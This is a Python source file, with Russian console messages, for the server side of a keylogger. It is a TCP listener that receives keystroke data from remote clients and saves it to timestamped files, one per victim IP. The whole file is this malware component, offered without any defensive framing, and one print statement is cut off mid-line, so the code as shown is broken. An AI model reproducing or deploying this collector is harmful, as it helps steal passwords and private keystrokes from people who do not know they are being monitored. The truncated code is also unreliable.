import socket
import threading
from datetime import datetime
import os

class KeylogServer:
    def __init__(self, host='0.0.0.0', port=9999):
        self.host = host
        self.port = port
        self.server_socket = None
        self.log_dir = 'received_logs'
        if not os.path.exists(self.log_dir):
            os.makedirs(self.log_dir)
    
    def get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "127.0.0.1"
    
    def start(self):
        self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        
        try:
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(5)
            local_ip = self.get_local_ip()
            print(f"Сервер запущен на {self.host}:{self.port}")
            print(f"IP компьютера для подключения: {local_ip}")
            print("Ожидание подключений...")
            
            while True:
                client_socket, addr = self.server_socket.accept()
                print(f"Подключение от {addr[0]}:{addr
                client_thread = threading.Thread(
                    target=self.handle_client,
                    args=(client_socket, addr)
                )
                client_thread.daemon = True
                client_thread.start()
                
        except Exception as e:
            print(f"Ошибка сервера: {e}")
        finally:
            if self.server_socket:
                self.server_socket.close()
    
    def handle_client(self, client_socket, addr):
        try:
            data = client_socket.recv(4096).decode('utf-8')
            
            if data:
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                filename = f"{self.log_dir}/keylog_{addr[0]}_{timestamp}.txt"
                
                with open(filename, 'a', encoding='utf-8') as f:
                    f.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]\n")
                    f.write(data)
                    f.write("\n" + "="*50 + "\n")
                
                print(f"[+] Данные сохранены в {filename}")
                
                client_socket.send("OK".encode('utf-8'))
            
        except Exception as e:
            print(f"Ошибка при обработке клиента {addr}: {e}")
        finally:
            client_socket.close()

if __name__ == "__main__":
    server = KeylogServer()
    try:
        server.start()
    except KeyboardInterrupt:
        print("\nСервер остановлен")
